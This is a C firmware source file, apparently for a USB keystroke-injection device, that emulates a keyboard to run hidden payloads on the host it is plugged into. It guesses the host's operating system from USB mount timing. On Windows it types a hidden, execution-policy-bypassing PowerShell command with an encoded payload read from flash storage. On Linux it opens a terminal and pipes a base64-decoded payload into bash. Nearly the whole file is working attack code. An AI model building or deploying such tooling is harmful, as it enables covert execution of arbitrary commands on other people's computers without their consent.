#include "payload_engine.h"

volatile bool g_linux_detected = false;
volatile uint32_t g_usb_mount_time = 0;

void type_string_fast(const char* str) {
    while (*str) {
        char c = *str;
        uint8_t key = 0;
        bool shift = false;

        if      (c >= 'a' && c <= 'z') key = KEY_A + (c - 'a');
        else if (c >= 'A' && c <= 'Z') { key = KEY_A + (c - 'A'); shift = true; }
        else if (c >= '1' && c <= '9') key = KEY_1 + (c - '1');
        else if (c == '0')             key = KEY_0;
        else if (c == ' ')             key = KEY_SPACE;
        else if (c == '-')             key = KEY_MINUS;
        else if (c == '=')             key = KEY_EQUAL;
        else if (c == '[')             key = KEY_LEFT_BRACE;
        else if (c == ']')             key = KEY_RIGHT_BRACE;
        else if (c == ';')             key = KEY_SEMICOLON;
        else if (c == '\'')            key = KEY_QUOTE;
        else if (c == ',')             key = KEY_COMMA;
        else if (c == '.')             key = KEY_PERIOD;
        else if (c == '/')             key = KEY_SLASH;
        else if (c == '\\')            key = KEY_BACKSLASH;
        else if (c == '`')             key = KEY_GRAVE;
        else if (c == '\n')            key = KEY_RETURN;
        else if (c == '\t')            key = KEY_TAB;
        else if (c == '!')             { key = KEY_1; shift = true; }
        else if (c == '@')             { key = KEY_2; shift = true; }
        else if (c == '#')             { key = KEY_3; shift = true; }
        else if (c == '$')             { key = KEY_4; shift = true; }
        else if (c == '%')             { key = KEY_5; shift = true; }
        else if (c == '^')             { key = KEY_6; shift = true; }
        else if (c == '&')             { key = KEY_7; shift = true; }
        else if (c == '*')             { key = KEY_8; shift = true; }
        else if (c == '(')             { key = KEY_9; shift = true; }
        else if (c == ')')             { key = KEY_0; shift = true; }
        else if (c == '_')             { key = KEY_MINUS; shift = true; }
        else if (c == '+')             { key = KEY_EQUAL; shift = true; }
        else if (c == '{')             { key = KEY_LEFT_BRACE; shift = true; }
        else if (c == '}')             { key = KEY_RIGHT_BRACE; shift = true; }
        else if (c == ':')             { key = KEY_SEMICOLON; shift = true; }
        else if (c == '"')             { key = KEY_QUOTE; shift = true; }
        else if (c == '<')             { key = KEY_COMMA; shift = true; }
        else if (c == '>')             { key = KEY_PERIOD; shift = true; }
        else if (c == '?')             { key = KEY_SLASH; shift = true; }
        else if (c == '|')             { key = KEY_BACKSLASH; shift = true; }
        else if (c == '~')             { key = KEY_GRAVE; shift = true; }

        if (key) {
            if (shift) Keyboard.press(KEY_LEFT_SHIFT);
            Keyboard.press(key);
            delayMicroseconds(1000);
            Keyboard.releaseAll();
            delayMicroseconds(1000);
        }
        str++;
    }
}

void execute_base64_windows(const char* path) {
    File f = LittleFS.open(path, "r");
    if (!f) { Serial.println("payload not found"); return; }

    type_string_fast("powershell -NoP -NonI -W Hidden -Exec Bypass -Enc ");

    char buf[513];
    size_t n;
    while ((n = f.readBytes(buf, 512)) > 0) {
        buf[n] = '\0';
        type_string_fast(buf);
    }
    f.close();

    Keyboard.press(KEY_RETURN);
    delayMicroseconds(1000);
    Keyboard.releaseAll();
}

void execute_base64_linux(const char* path) {
    File f = LittleFS.open(path, "r");
    if (!f) { Serial.println("payload not found"); return; }

    // Open terminal: Ctrl+Alt+T
    Keyboard.press(KEY_LEFT_CTRL);
    Keyboard.press(KEY_LEFT_ALT);
    Keyboard.press(KEY_T);
    delayMicroseconds(1000);
    Keyboard.releaseAll();
    delay(500);

    type_string_fast("echo '");

    char buf[513];
    size_t n;
    while ((n = f.readBytes(buf, 512)) > 0) {
        buf[n] = '\0';
        type_string_fast(buf);
    }
    f.close();

    type_string_fast("' | base64 -d | bash");

    Keyboard.press(KEY_RETURN);
    delayMicroseconds(1000);
    Keyboard.releaseAll();
}

HostOS detect_os() {
    if (g_linux_detected) return OS_LINUX;
    if (g_usb_mount_time > 7000) return OS_LINUX;
    return OS_WINDOWS;
}

void execute_payload_for_os(HostOS os) {
    if (os == OS_LINUX) execute_base64_linux("/payload_linux.b64");
    else                execute_base64_windows("/payload_windows.b64");
}

void payload_engine_init() {}